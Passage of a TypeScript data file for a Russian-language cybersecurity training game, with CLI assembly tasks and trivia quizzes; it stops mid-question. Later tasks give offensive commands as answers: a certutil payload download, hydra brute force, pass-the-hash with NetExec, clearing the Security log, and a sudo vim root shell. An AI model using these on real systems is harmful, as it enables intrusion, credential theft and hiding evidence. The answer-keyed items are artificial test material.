import type { BlitzCommandTask, BlitzTriviaQuestion } from '../types';

/**
 * CYBER//ZERO BLITZ COMMANDS (CLI SPEED ASSEMBLY)
 * Fast 30-second token assembly challenges aligned with Curriculum Modules 1 and 2.
 */
export const BLITZ_COMMANDS: BlitzCommandTask[] = [
  // --- MODULE 1: NEED FOR CYBERSECURITY ---
  {
    id: 'cmd_m1_1',
    minModule: 1,
    minSector: 0,
    scenario: 'Вывести в Linux все слушающие TCP и UDP сокеты с отображением номеров портов и PID процессов',
    targetCommand: 'ss -tulnp',
    tokens: ['ss', '-tulnp', 'netstat', '-ano', 'grep', 'listen', 'curl', 'iptables'],
    topicTags: ['network-ports', 'linux-cli', 'sockets']
  },
  {
    id: 'cmd_m1_2',
    minModule: 1,
    minSector: 0,
    scenario: 'Просмотреть в PowerShell активные слушающие TCP-подключения для аудита сетевого периметра хоста',
    targetCommand: 'Get-NetTCPConnection -State Listen',
    tokens: ['Get-NetTCPConnection', '-State', 'Listen', 'Select-Object', 'LocalPort', 'netstat', 'Stop-Process'],
    topicTags: ['network-ports', 'powershell', 'sockets']
  },
  {
    id: 'cmd_m1_3',
    minModule: 1,
    minSector: 0,
    scenario: 'Вывести активные сетевые подключения с цифровыми адресами и идентификаторами процессов (PID)',
    targetCommand: 'netstat -ano',
    tokens: ['netstat', '-ano', '-tulnp', 'ss', '| findstr', 'tasklist', 'kill'],
    topicTags: ['network-ports', 'netstat', 'windows-cli']
  },
  {
    id: 'cmd_m1_4',
    minModule: 1,
    minSector: 0,
    scenario: 'Установить права rwxr-xr-x (владелец: все, группа и остальные: чтение/запуск) на скрипт scanner.sh',
    targetCommand: 'chmod 755 scanner.sh',
    tokens: ['chmod', '755', 'scanner.sh', '644', '-R', 'chown', 'root'],
    topicTags: ['linux-perms', 'chmod']
  },
  {
    id: 'cmd_m1_5',
    minModule: 1,
    minSector: 0,
    scenario: 'Вывести список всех запущенных процессов в системе со столбцами пользователя и командной строки',
    targetCommand: 'ps aux',
    tokens: ['ps', 'aux', '-ef', 'top', '| grep root', 'kill -9', 'systemd'],
    topicTags: ['linux-fhs', 'processes', 'ps']
  },
  {
    id: 'cmd_m1_6',
    minModule: 1,
    minSector: 0,
    scenario: 'Проверить статус и активное состояние демона защищенного удаленного доступа sshd в systemd',
    targetCommand: 'systemctl status sshd',
    tokens: ['systemctl', 'status', 'sshd', 'service', 'start', 'restart', 'stop'],
    topicTags: ['systemd', 'services', 'ssh']
  },

  // --- MODULE 2: ATTACKS, CONCEPTS & TECHNIQUES ---
  {
    id: 'cmd_m2_1',
    minModule: 2,
    minSector: 0,
    scenario: 'Проверить файл статического разрешения DNS в Linux на наличие поддельных IP-адресов атакующего',
    targetCommand: 'cat /etc/hosts',
    tokens: ['cat', '/etc/hosts', '/etc/resolv.conf', 'nano', 'grep', '127.0.0.1', 'dns'],
    topicTags: ['dns-spoofing', 'linux-fhs', 'mitm']
  },
  {
    id: 'cmd_m2_2',
    minModule: 2,
    minSector: 0,
    scenario: 'Очистить отравленный кэш локального DNS-клиента в Windows PowerShell',
    targetCommand: 'Clear-DnsClientCache',
    tokens: ['Clear-DnsClientCache', 'Get-DnsClientCache', 'ipconfig', '/flushdns', 'Restart-Service', 'dns'],
    topicTags: ['dns-spoofing', 'powershell', 'mitm']
  },
  {
    id: 'cmd_m2_3',
    minModule: 2,
    minSector: 0,
    scenario: 'Вывести записи локального DNS-кэша в PowerShell для поиска признаков DNS Cache Poisoning',
    targetCommand: 'Get-DnsClientCache',
    tokens: ['Get-DnsClientCache', 'Clear-DnsClientCache', 'Select-Object', 'Entry', 'Resolve-DnsName', 'dns'],
    topicTags: ['dns-spoofing', 'powershell', 'mitm']
  },
  {
    id: 'cmd_m2_4',
    minModule: 2,
    minSector: 0,
    scenario: 'Проверить текущее состояние системного DNS-резолвера и адреса DNS-серверов в Linux',
    targetCommand: 'resolvectl status',
    tokens: ['resolvectl', 'status', 'systemctl', 'restart', 'systemd-resolved', 'cat', 'ip'],
    topicTags: ['dns-spoofing', 'linux-cli', 'systemd']
  },
  {
    id: 'cmd_m2_5',
    minModule: 2,
    minSector: 0,
    scenario: 'Проверить список теневых копий томов в Windows для контроля активности шифровальщиков (Ransomware)',
    targetCommand: 'vssadmin list shadows',
    tokens: ['vssadmin', 'list', 'shadows', 'delete', 'all', 'wbadmin', 'bcp', 'diskpart'],
    topicTags: ['ransomware', 'windows-cli', 'vss']
  },
  {
    id: 'cmd_m2_6',
    minModule: 2,
    minSector: 0,
    scenario: 'Вывести список назначенных привилегий текущей учетной записи в Windows для проверки эскалации прав',
    targetCommand: 'whoami /priv',
    tokens: ['whoami', '/priv', '/all', '/user', 'net user', 'hostname', 'query'],
    topicTags: ['privilege-escalation', 'windows-cli']
  }
];

/**
 * CYBER//ZERO BLITZ TRIVIA (CYBER BLITZ 60-SEC SPRINT)
 * Rapid-fire 4-option trivia aligned directly with Curriculum Modules 1 and 2.
 */
export const BLITZ_TRIVIA: BlitzTriviaQuestion[] = [
  // --- MODULE 1: NEED FOR CYBERSECURITY ---
  {
    id: 'triv_m1_1',
    minModule: 1,
    minSector: 0,
    question: 'Какой принцип триады CIA нарушен при несанкционированном скачивании и публикации закрытой базы данных?',
    options: ['Confidentiality (Конфиденциальность)', 'Integrity (Целостность)', 'Availability (Доступность)', 'Non-Repudiation (Неотрекаемость)'],
    correctIndex: 0,
    topicTags: ['cia-triad', 'confidentiality']
  },
  {
    id: 'triv_m1_2',
    minModule: 1,
    minSector: 0,
    question: 'Хакер перехватил пакет и изменил номер банковского счета получателя. Какой принцип триады CIA был нарушен?',
    options: ['Integrity (Целостность)', 'Confidentiality (Конфиденциальность)', 'Availability (Доступность)', 'Accountability (Подотчетность)'],
    correctIndex: 0,
    topicTags: ['cia-triad', 'integrity']
  },
  {
    id: 'triv_m1_3',
    minModule: 1,
    minSector: 0,
    question: 'Массированная DDoS-атака типа SYN Flood положила сайт интернет-магазина. Какой принцип триады CIA пострадал?',
    options: ['Availability (Доступность)', 'Confidentiality (Конфиденциальность)', 'Integrity (Целостность)', 'Authenticity (Подлинность)'],
    correctIndex: 0,
    topicTags: ['cia-triad', 'availability']
  },
  {
    id: 'triv_m1_4',
    minModule: 1,
    minSector: 0,
    question: 'Как называют исследователей безопасности, ищущих уязвимости без договора, но не преследующих криминальных целей?',
    options: ['Gray Hat (Серые шляпы)', 'White Hat (Белые шляпы)', 'Black Hat (Чёрные шляпы)', 'Script Kiddies (Скрипт-кидди)'],
    correctIndex: 0,
    topicTags: ['threat-actors', 'ethics']
  },
  {
    id: 'triv_m1_5',
    minModule: 1,
    minSector: 0,
    question: 'Какая категория атакующих запускает готовые эксплойты и стрессеры из Telegram вслепую без понимания сути уязвимости?',
    options: ['Script Kiddies (Скрипт-кидди)', 'State-Sponsored (APT)', 'Vulnerability Brokers', 'Hacktivists'],
    correctIndex: 0,
    topicTags: ['threat-actors', 'script-kiddie']
  },
  {
    id: 'triv_m1_6',
    minModule: 1,
    minSector: 0,
    question: 'Высокопрофессиональные правительственные кибергруппировки с огромным бюджетом и скрытным присутствием — это:',
    options: ['State-Sponsored / APT', 'Hacktivists', 'Script Kiddies', 'Gray Hats'],
    correctIndex: 0,
    topicTags: ['threat-actors', 'apt']
  },
  {
    id: 'triv_m1_7',
    minModule: 1,
    minSector: 0,
    question: 'Какой вектор первоначального доступа использовал червь Stuxnet для преодоления изолированного контура (Air-Gap)?',
    options: ['USB-флешки через уязвимость ярлыков .lnk', 'Фишинговые письма с вредоносным макросом', 'Удаленный перебор пароля по RDP', 'Взлом публичного Wi-Fi роутера'],
    correctIndex: 0,
    topicTags: ['stuxnet', 'air-gap']
  },
  {
    id: 'triv_m1_8',
    minModule: 1,
    minSector: 0,
    question: 'Какое промышленное оборудование вывел из строя червь Stuxnet на заводе в Натанзе путем резонансного саботажа?',
    options: ['Газовые центрифуги обогащения урана', 'Серверы баз данных Oracle', 'Сетевые коммутаторы Cisco', 'Дизельные генераторы питания'],
    correctIndex: 0,
    topicTags: ['stuxnet', 'ics-scada']
  },
  {
    id: 'triv_m1_9',
    minModule: 1,
    minSector: 0,
    question: 'С каким софтом контроллеров (ПЛК) взаимодействовал червь Stuxnet, подменяя телеметрию на экранах операторов?',
    options: ['Siemens SIMATIC WinCC / Step 7', 'Microsoft Active Directory', 'Schneider Electric EcoStruxure', 'Apache Kafka'],
    correctIndex: 0,
    topicTags: ['stuxnet', 'ics-scada']
  },
  {
    id: 'triv_m1_10',
    minModule: 1,
    minSector: 0,
    question: 'Какая современная Linux-утилита служит быстрой альтернативой netstat для вывода сокетов, портов и связанных PID?',
    options: ['ss', 'ping', 'traceroute', 'curl'],
    correctIndex: 0,
    topicTags: ['network-ports', 'linux-cli']
  },
  {
    id: 'triv_m1_11',
    minModule: 1,
    minSector: 0,
    question: 'Какое кольцо аппаратной защиты процессора (CPU Ring) обладает максимальными привилегиями ядра ОС?',
    options: ['Ring 0 (Kernel Mode)', 'Ring 1', 'Ring 2', 'Ring 3 (User Mode)'],
    correctIndex: 0,
    topicTags: ['hardware-arch', 'rings']
  },
  {
    id: 'triv_m1_12',
    minModule: 1,
    minSector: 0,
    question: 'В каком файле Linux хранятся защищенные соленые хеши паролей локальных пользователей?',
    options: ['/etc/shadow', '/etc/passwd', '/etc/group', '/var/log/auth.log'],
    correctIndex: 0,
    topicTags: ['linux-fhs', 'passwords']
  },
  {
    id: 'triv_m1_13',
    minModule: 1,
    minSector: 0,
    question: 'Какой порт по умолчанию использует протокол SSH для защищенного сетевого терминального доступа?',
    options: ['22', '80', '443', '3389'],
    correctIndex: 0,
    topicTags: ['network-ports', 'ssh']
  },

  // --- MODULE 2: ATTACKS, CONCEPTS & TECHNIQUES ---
  {
    id: 'triv_m2_1',
    minModule: 2,
    minSector: 0,
    question: 'Какая кодовая ошибка позволяет перезаписать указатель адреса возврата на стеке и перехватить поток выполнения?',
    options: ['Buffer Overflow (Переполнение буфера)', 'Cross-Site Scripting (XSS)', 'SQL Injection', 'Race Condition'],
    correctIndex: 0,
    topicTags: ['vulnerabilities', 'buffer-overflow']
  },
  {
    id: 'triv_m2_2',
    minModule: 2,
    minSector: 0,
    question: 'Аппаратная атака, при которой высокочастотное чтение ряда ячеек памяти DRAM вызывает смену бита в соседнем ряду:',
    options: ['Rowhammer', 'Meltdown', 'Spectre', 'DMA Leech'],
    correctIndex: 0,
    topicTags: ['hardware-vulnerabilities', 'rowhammer']
  },
  {
    id: 'triv_m2_3',
    minModule: 2,
    minSector: 0,
    question: 'Какая процессорная уязвимость позволяет пользовательскому процессу читать память ядра через побочный канал кэша?',
    options: ['Meltdown', 'Heartbleed', 'Shellshock', 'EternalBlue'],
    correctIndex: 0,
    topicTags: ['hardware-vulnerabilities', 'meltdown']
  },
  {
    id: 'triv_m2_4',
    minModule: 2,
    minSector: 0,
    question: 'В чём заключается ключевое отличие сетевого червя (Worm) от классического вируса?',
    options: [
      'Червь распространяется по сети автономно без действий пользователя',
      'Червь не может содержать деструктивную боевую нагрузку',
      'Червь заражает только файлы офисных документов',
      'Вирус распространяется без запуска исполняемого файла'
    ],
    correctIndex: 0,
    topicTags: ['malware', 'worms']
  },
  {
    id: 'triv_m2_5',
    minModule: 2,
    minSector: 0,
    question: 'Вредоносное ПО, маскирующееся под легитимный софт для предоставления скрытого удаленного доступа (RAT):',
    options: ['Троян (Trojan Horse)', 'Сетевой червь', 'Логическая бомба', 'Буткит'],
    correctIndex: 0,
    topicTags: ['malware', 'trojans']
  },
  {
    id: 'triv_m2_6',
    minModule: 2,
    minSector: 0,
    question: 'Какая вредоносная программа внедряется в Ring 0 ядра и модифицирует сисколлы для скрытия своих процессов и файлов?',
    options: ['Руткит (Rootkit)', 'Кейлоггер', 'Браузерный стилер', 'Скрипт-кидди стрессер'],
    correctIndex: 0,
    topicTags: ['malware', 'rootkits']
  },
  {
    id: 'triv_m2_7',
    minModule: 2,
    minSector: 0,
    question: 'Фишинговая атака, направленная исключительно на топ-менеджеров, директоров и лиц с правом финансовой подписи:',
    options: ['Whaling (Китобойный промысел)', 'Baiting (Приманка)', 'Vishing (Голосовой фишинг)', 'Vulnerability Brokering'],
    correctIndex: 0,
    topicTags: ['social-engineering', 'phishing']
  },
  {
    id: 'triv_m2_8',
    minModule: 2,
    minSector: 0,
    question: 'Атака социальной инженерии с подбрасыванием зараженной флешки с логотипом компании на парковку сотрудников:',
    options: ['Baiting (Приманка)', 'Pretexting (Предлог)', 'Quid Pro Quo', 'Whaling'],
    correctIndex: 0,
    topicTags: ['social-engineering', 'baiting']
  },
  {
    id: 'triv_m2_9',
    minModule: 2,
    minSector: 0,
    question: 'Что добавляют к паролю перед хешированием для нейтрализации атак по предварительно рассчитанным радужным таблицам?',
    options: ['Криптографическую соль (Salt)', 'Имя пользователя', 'Контрольную сумму CRC32', 'Номер порта'],
    correctIndex: 0,
    topicTags: ['passwords', 'salting']
  },
  {
    id: 'triv_m2_10',
    minModule: 2,
    minSector: 0,
    question: 'Атака, при которой украденные из одного сервиса пары логин:пароль автоматически перебираются на тысячах других сайтов:',
    options: ['Credential Stuffing', 'Password Spraying', 'Rainbow Table Attack', 'Dictionary Attack'],
    correctIndex: 0,
    topicTags: ['passwords', 'credential-stuffing']
  },
  {
    id: 'triv_m2_11',
    minModule: 2,
    minSector: 0,
    question: 'Какая сетевая атака отправляет ложные ARP-ответы для привязки IP-адреса шлюза к MAC-адресу атакующего в локальной сети?',
    options: ['ARP Poisoning / Spoofing', 'DNS Amplification', 'SYN Flood', 'BGP Hijacking'],
    correctIndex: 0,
    topicTags: ['network-attacks', 'arp-spoofing']
  },
  {
    id: 'triv_m2_12',
    minModule: 2,
    minSector: 0,
    question: 'Скрытная атака, при которой хакеры внедряют вредоносный бэкдор в официальный апдейтер или сборку вендора (как в SolarWinds):',
    options: ['Supply Chain Attack (Атака на цепочку поставок)', 'Waterholing', 'Replay Attack', 'Cryptojacking'],
    correctIndex: 0,
    topicTags: ['apt', 'supply-chain']
  },
  {
    id: 'triv_m2_13',
    minModule: 2,
    minSector: 0,
    question: 'Как называется отрезок времени между обнаружением неизвестной разработчику уязвимости (0-day) и установкой патча всеми жертвами?',
    options: ['Окно уязвимости (Vulnerability Window)', 'Kill Chain Phase', 'Air-Gap Interval', 'Mean Time to Detect (MTTD)'],
    correctIndex: 0,
    topicTags: ['vulnerabilities', 'zero-day']
  }
];

/**
 * CYBER//ZERO SECTOR 1 BLITZ COMMANDS (CLI SPEED ASSEMBLY)
 * Advanced CLI speed assembly challenges aligned with Sector 1 (Modules M06..M10).
 */
export const SECTOR_01_BLITZ_COMMANDS: BlitzCommandTask[] = [
  {
    id: 'cmd_s1_1',
    minModule: 6,
    minSector: 1,
    scenario: 'Запустить полуоткрытое SYN-сканирование всех 65535 TCP-портов целевого хоста 10.129.2.28',
    targetCommand: 'nmap -sS -p- 10.129.2.28',
    tokens: ['nmap', '-sS', '-p-', '10.129.2.28', '-sT', '-sU', '--open', '-Pn'],
    topicTags: ['nmap', 'syn-scan', 'ports']
  },
  {
    id: 'cmd_s1_2',
    minModule: 6,
    minSector: 1,
    scenario: 'Определить версии демонов и запустить скрипты NSE по умолчанию для хоста 10.129.2.28',
    targetCommand: 'nmap -sV -sC 10.129.2.28',
    tokens: ['nmap', '-sV', '-sC', '10.129.2.28', '-sS', '-O', '-A', '--script'],
    topicTags: ['nmap', 'nse', 'version-detection']
  },
  {
    id: 'cmd_s1_3',
    minModule: 8,
    minSector: 1,
    scenario: 'Запросить трансфер DNS-зоны target.corp с авторитетного сервера ns1.target.corp',
    targetCommand: 'dig axfr @ns1.target.corp target.corp',
    tokens: ['dig', 'axfr', '@ns1.target.corp', 'target.corp', 'any', 'host', '-t', 'zone'],
    topicTags: ['dns', 'axfr', 'dig']
  },
  {
    id: 'cmd_s1_4',
    minModule: 10,
    minSector: 1,
    scenario: 'Отфильтровать в дамп-файле capture.pcap только входящие HTTP-запросы с помощью tshark',
    targetCommand: 'tshark -r capture.pcap -Y http.request',
    tokens: ['tshark', '-r', 'capture.pcap', '-Y', 'http.request', 'tcpdump', '-nn', 'port'],
    topicTags: ['tshark', 'wireshark', 'packet-analysis']
  },
  {
    id: 'cmd_s1_5',
    minModule: 10,
    minSector: 1,
    scenario: 'Пробросить локальный порт 8080 на внутренний порт 80 шлюза jump.corp',
    targetCommand: 'ssh -L 8080:127.0.0.1:80 user@jump.corp',
    tokens: ['ssh', '-L', '8080:127.0.0.1:80', 'user@jump.corp', '-R', '-D', '1080', '-N'],
    topicTags: ['ssh-port-forwarding', 'tunnels', 'pivoting']
  },
  {
    id: 'cmd_s1_6',
    minModule: 10,
    minSector: 1,
    scenario: 'Создать динамический SOCKS5-прокси на порту 1080 через SSH-соединение с jump.corp',
    targetCommand: 'ssh -D 1080 user@jump.corp',
    tokens: ['ssh', '-D', '1080', 'user@jump.corp', '-L', '8080', '-p', '2222'],
    topicTags: ['socks-proxy', 'ssh-dynamic', 'pivoting']
  },
  {
    id: 'cmd_s1_7',
    minModule: 7,
    minSector: 1,
    scenario: 'Вывести текущие записи ARP-соседей канального уровня в Linux',
    targetCommand: 'ip neigh show',
    tokens: ['ip', 'neigh', 'show', 'arp', '-a', 'route', 'dev', 'eth0'],
    topicTags: ['linux-cli', 'ip-neigh', 'arp']
  },
  {
    id: 'cmd_s1_8',
    minModule: 6,
    minSector: 1,
    scenario: 'Запустить перехват трафика на интерфейсе eth0 для порта 80 без DNS-резолвинга',
    targetCommand: 'tcpdump -nn -i eth0 port 80',
    tokens: ['tcpdump', '-nn', '-i', 'eth0', 'port', '80', 'host', 'tshark'],
    topicTags: ['tcpdump', 'packet-capture', 'bpf']
  },
  {
    id: 'cmd_s1_9',
    minModule: 9,
    minSector: 1,
    scenario: 'Подключиться к подозрительному порту 2121 через Netcat в числовом подробном режиме',
    targetCommand: 'nc -nv 10.129.2.28 2121',
    tokens: ['nc', '-nv', '10.129.2.28', '2121', 'telnet', 'curl', 'ping', '-z'],
    topicTags: ['netcat', 'cli-tools', 'troubleshooting']
  },
  {
    id: 'cmd_s1_10',
    minModule: 8,
    minSector: 1,
    scenario: 'Выполнить пассивный поиск поддоменов target.corp в тихом режиме через subfinder',
    targetCommand: 'subfinder -d target.corp -silent',
    tokens: ['subfinder', '-d', 'target.corp', '-silent', 'amass', 'enum', '-all', 'dig'],
    topicTags: ['subfinder', 'reconnaissance', 'dns']
  }
];

/**
 * CYBER//ZERO SECTOR 1 BLITZ TRIVIA QUESTIONS
 * High-speed sprint trivia covering Modules M06..M10.
 */
export const SECTOR_01_BLITZ_TRIVIA: BlitzTriviaQuestion[] = [
  {
    id: 'triv_s1_1',
    minModule: 6,
    minSector: 1,
    question: 'Какой транспортный протокол модели OSI гарантирует доставку и строгий порядок пакетов через 3-Way Handshake?',
    options: ['TCP', 'UDP', 'ICMP', 'IGMP'],
    correctIndex: 0,
    topicTags: ['tcp', 'osi-model', 'handshake']
  },
  {
    id: 'triv_s1_2',
    minModule: 7,
    minSector: 1,
    question: 'Сколько полезных адресов для хостов доступно в подсети IPv4 с маской /24?',
    options: ['254 адреса', '256 адресов', '512 адресов', '128 адресов'],
    correctIndex: 0,
    topicTags: ['subnetting', 'cidr', 'ipv4']
  },
  {
    id: 'triv_s1_3',
    minModule: 7,
    minSector: 1,
    question: 'Какой IP-адрес сервиса метаданных IMDS в облаках AWS/GCP часто эксплуатируется через уязвимости SSRF?',
    options: ['169.254.169.254', '127.0.0.1', '192.168.1.1', '10.0.0.1'],
    correctIndex: 0,
    topicTags: ['cloud-security', 'imds', 'ssrf']
  },
  {
    id: 'triv_s1_4',
    minModule: 7,
    minSector: 1,
    question: 'Какая атака канального уровня подменяет соответствие MAC-адреса шлюза через фальшивые ответы Gratuitous ARP?',
    options: ['ARP Poisoning / Spoofing', 'DNS Poisoning', 'SYN Flood', 'BGP Hijacking'],
    correctIndex: 0,
    topicTags: ['arp', 'mitm', 'network-attacks']
  },
  {
    id: 'triv_s1_5',
    minModule: 8,
    minSector: 1,
    question: 'Какой тип ресурсной записи DNS используется для публикации белого списка доверенных IP-адресов почтовых серверов (SPF)?',
    options: ['TXT', 'MX', 'CNAME', 'PTR'],
    correctIndex: 0,
    topicTags: ['dns', 'spf', 'email-security']
  },
  {
    id: 'triv_s1_6',
    minModule: 8,
    minSector: 1,
    question: 'Какая строжайшая политика DMARC предписывает почтовым серверам немедленно отклонять и отбрасывать поддельные письма?',
    options: ['p=reject', 'p=none', 'p=quarantine', 'p=audit'],
    correctIndex: 0,
    topicTags: ['dmarc', 'email-defense', 'anti-spoofing']
  },
  {
    id: 'triv_s1_7',
    minModule: 8,
    minSector: 1,
    question: 'Какой порт по умолчанию слушает служба удаленного управления Windows Remote Management (WinRM) по протоколу HTTP?',
    options: ['5985', '5986', '445', '3389'],
    correctIndex: 0,
    topicTags: ['winrm', 'windows-ports', 'networking']
  },
  {
    id: 'triv_s1_8',
    minModule: 8,
    minSector: 1,
    question: 'Какая критическая уязвимость протокола SMBv1 была использована червем WannaCry для удаленного выполнения кода (RCE)?',
    options: ['EternalBlue (MS17-010)', 'Heartbleed', 'Shellshock', 'BlueKeep'],
    correctIndex: 0,
    topicTags: ['smb', 'eternalblue', 'rce']
  },
  {
    id: 'triv_s1_9',
    minModule: 8,
    minSector: 1,
    question: 'Какой инструмент часто используется для отравления широковещательных запросов LLMNR/NetBIOS и перехвата хэшей NetNTLMv2?',
    options: ['Responder', 'Nmap', 'Wireshark', 'Hydra'],
    correctIndex: 0,
    topicTags: ['responder', 'llmnr', 'ntlm']
  },
  {
    id: 'triv_s1_10',
    minModule: 9,
    minSector: 1,
    question: 'Что означает статус порта filtered в отчете сканера Nmap?',
    options: ['Пакеты зондирования отброшены брандмауэром без ответа либо заблокированы ICMP', 'Порт открыт и принимает данные', 'Порт закрыт и вернул пакет RST', 'На порту обнаружен вирус'],
    correctIndex: 0,
    topicTags: ['nmap', 'port-states', 'firewalls']
  },
  {
    id: 'triv_s1_11',
    minModule: 9,
    minSector: 1,
    question: 'Какая опция Nmap позволяет гарантированно дождаться ответа от службы с искусственной задержкой баннера в 15 секунд?',
    options: ['--min-rtt-timeout 15s', '-T5', '--max-retries 0', '-sU'],
    correctIndex: 0,
    topicTags: ['nmap', 'rtt', 'timeouts']
  },
  {
    id: 'triv_s1_12',
    minModule: 10,
    minSector: 1,
    question: 'Какая функция Wireshark реконструирует разрозненные сегменты в непрерывный читаемый диалог прикладного уровня?',
    options: ['Follow TCP Stream', 'Export Objects', 'Protocol Hierarchy', 'Expert Information'],
    correctIndex: 0,
    topicTags: ['wireshark', 'follow-tcp-stream', 'forensics']
  },
  {
    id: 'triv_s1_13',
    minModule: 10,
    minSector: 1,
    question: 'Какой ключ SSH создает динамический локальный SOCKS5-прокси для маршрутизации трафика утилит через туннель?',
    options: ['-D', '-L', '-R', '-X'],
    correctIndex: 0,
    topicTags: ['ssh-dynamic', 'socks-proxy', 'pivoting']
  },
  {
    id: 'triv_s1_14',
    minModule: 10,
    minSector: 1,
    question: 'Какое решение Microsoft устраняет вектор Pass-the-Hash за счет уникализации паролей локального администратора на каждом хосте?',
    options: ['LAPS (Local Administrator Password Solution)', 'BitLocker', 'AppLocker', 'Windows Defender'],
    correctIndex: 0,
    topicTags: ['laps', 'pass-the-hash', 'active-directory']
  },
  {
    id: 'triv_s1_15',
    minModule: 10,
    minSector: 1,
    question: 'Какая аномалия дерева процессов в системе EDR однозначно указывает на исполнение веб-шелла?',
    options: ['Процесс веб-сервера (nginx/w3wp.exe) порождает cmd.exe или sh', 'Процесс explorer.exe запускает браузер Chrome', 'Процесс svchost.exe запускает службу времени', 'Процесс spoolsv.exe отправляет файл на печать'],
    correctIndex: 0,
    topicTags: ['edr', 'process-tree', 'webshell-detection']
  }
];

/**
 * CYBER//ZERO SECTOR 2 BLITZ COMMANDS (CLI SPEED ASSEMBLY)
 * Advanced CLI speed assembly challenges aligned with Sector 2 (Modules M11..M15).
 */
export const SECTOR_02_BLITZ_COMMANDS: BlitzCommandTask[] = [
  {
    id: 'cmd_s2_1',
    minModule: 11,
    minSector: 2,
    scenario: 'Найти все исполняемые файлы с установленным SUID-битом в файловой системе Linux с подавлением ошибок',
    targetCommand: 'find / -perm -4000 -type f 2>/dev/null',
    tokens: ['find', '/', '-perm', '-4000', '-type', 'f', '2>/dev/null', '-name', 'sudo', 'ls'],
    topicTags: ['suid', 'privilege-escalation', 'linux-cli']
  },
  {
    id: 'cmd_s2_2',
    minModule: 11,
    minSector: 2,
    scenario: 'Рекурсивно опросить систему на наличие бинарников с расширенными правами POSIX Capabilities',
    targetCommand: 'getcap -r / 2>/dev/null',
    tokens: ['getcap', '-r', '/', '2>/dev/null', 'setcap', 'cap_setuid+ep', 'grep', 'sudo'],
    topicTags: ['capabilities', 'privilege-escalation', 'linux-cli']
  },
  {
    id: 'cmd_s2_3',
    minModule: 13,
    minSector: 2,
    scenario: 'Поднять быстрый веб-сервер на Python 3 на порту 8000 для отдачи пейлоадов и инструментов',
    targetCommand: 'python3 -m http.server 8000',
    tokens: ['python3', '-m', 'http.server', '8000', 'php', '-S', 'curl', 'wget'],
    topicTags: ['file-transfers', 'python', 'http-server']
  },
  {
    id: 'cmd_s2_4',
    minModule: 13,
    minSector: 2,
    scenario: 'Скачать бинарник winPEAS.exe с сервера 10.10.14.5 через системный LOLBin certutil',
    targetCommand: 'certutil -urlcache -split -f http://10.10.14.5/winPEAS.exe winPEAS.exe',
    tokens: ['certutil', '-urlcache', '-split', '-f', 'http://10.10.14.5/winPEAS.exe', 'winPEAS.exe', 'bitsadmin', '/transfer', 'curl'],
    topicTags: ['lolbins', 'certutil', 'file-transfers', 'windows-cli']
  },
  {
    id: 'cmd_s2_5',
    minModule: 14,
    minSector: 2,
    scenario: 'Запустить атаку перебором паролей по словарю rockyou.txt на сервис SSH хоста 10.129.2.28 для логина admin',
    targetCommand: 'hydra -l admin -P rockyou.txt ssh://10.129.2.28',
    tokens: ['hydra', '-l', 'admin', '-P', 'rockyou.txt', 'ssh://10.129.2.28', '-s', '22', 'john', '-t', '4'],
    topicTags: ['hydra', 'brute-force', 'password-attacks']
  },
  {
    id: 'cmd_s2_6',
    minModule: 14,
    minSector: 2,
    scenario: 'Запустить взлом файла хэшей hashes.txt по словарю rockyou.txt в утилите John the Ripper',
    targetCommand: 'john --wordlist=rockyou.txt hashes.txt',
    tokens: ['john', '--wordlist=rockyou.txt', 'hashes.txt', '--format=raw-md5', 'hashcat', '-m', '0'],
    topicTags: ['john-the-ripper', 'hash-cracking', 'wordlists']
  },
  {
    id: 'cmd_s2_7',
    minModule: 14,
    minSector: 2,
    scenario: 'Конвертировать закрытый SSH-ключ id_rsa в формат хэша для последующего подбора пароля в John',
    targetCommand: 'ssh2john id_rsa',
    tokens: ['ssh2john', 'id_rsa', '>', 'id_rsa.hash', 'john', 'zip2john', 'chmod'],
    topicTags: ['ssh2john', 'ssh-keys', 'hash-extraction']
  },
  {
    id: 'cmd_s2_8',
    minModule: 14,
    minSector: 2,
    scenario: 'Провести атаку Pass-the-Hash на подсеть через NetExec с учетной записью Administrator и NTLM-хэшем',
    targetCommand: 'nxc smb 10.10.10.0/24 -u Administrator -H 8846f7eaee8fb117ad06bdd830b7586c',
    tokens: ['nxc', 'smb', '10.10.10.0/24', '-u', 'Administrator', '-H', '8846f7eaee8fb117ad06bdd830b7586c', '--local-auth', 'crackmapexec', 'evil-winrm'],
    topicTags: ['netexec', 'pass-the-hash', 'lateral-movement']
  },
  {
    id: 'cmd_s2_9',
    minModule: 15,
    minSector: 2,
    scenario: 'Очистить журнал событий безопасности Security в Windows с помощью штатной утилиты wevtutil',
    targetCommand: 'wevtutil cl Security',
    tokens: ['wevtutil', 'cl', 'Security', 'System', 'Application', 'clear-eventlog', 'rm'],
    topicTags: ['anti-forensics', 'wevtutil', 'event-logs']
  },
  {
    id: 'cmd_s2_10',
    minModule: 11,
    minSector: 2,
    scenario: 'Эскалировать привилегии до root через запуск шелла из разрешенного в sudo бинарника vim (GTFOBins)',
    targetCommand: 'sudo vim -c :!/bin/bash',
    tokens: ['sudo', 'vim', '-c', ':!/bin/bash', 'nano', 'less', '/bin/sh', '-u'],
    topicTags: ['gtfobins', 'sudo', 'privilege-escalation']
  }
];

/**
 * CYBER//ZERO SECTOR 2 BLITZ TRIVIA QUESTIONS
 * High-speed sprint trivia covering Modules M11..M15.
 */
export const SECTOR_02_BLITZ_TRIVIA: BlitzTriviaQuestion[] = [
  {
    id: 'triv_s2_1',
    minModule: 11,
    minSector: 2,
    question: 'Какая утилита Linux сканирует файловую систему на наличие расширенных POSIX-полномочий исполняемых файлов (Linux Capabilities)?',
    options: ['getcap', 'setcap', 'capsh', 'ls -cap'],
    correctIndex: 0,
    topicTags: ['capabilities', 'linux-privesc']
  },
  {
    id: 'triv_s2_2',
    minModule: 11,
    minSector: 2,
    question: 'Какая привилегия POSIX Capabilities позволяет непривилегированному бинарнику менять реальный и эффективный UID процесса на 0 (root)?',
    options: ['cap_setuid', 'cap_net_bind_service', 'cap_sys_admin', 'cap_chown'],
    correctIndex: 0,
    topicTags: ['capabilities', 'privilege-escalation']
  },
  {
    id: 'triv_s2_3',
    minModule: 11,
    minSector: 2,
    question: 'Какой онлайн-каталог является главным авторитетным справочником по побегу из ограниченных бинарников и злоупотреблению SUID/sudo в Unix?',
    options: ['GTFOBins', 'LOLBAS', 'Exploit-DB', 'PayloadsAllTheThings'],
    correctIndex: 0,
    topicTags: ['gtfobins', 'sudo', 'privilege-escalation']
  },
  {
    id: 'triv_s2_4',
    minModule: 11,
    minSector: 2,
    question: 'Какой параметр ядра в /etc/sysctl.conf активирует полную рандомизацию адресного пространства (ASLR) в Linux?',
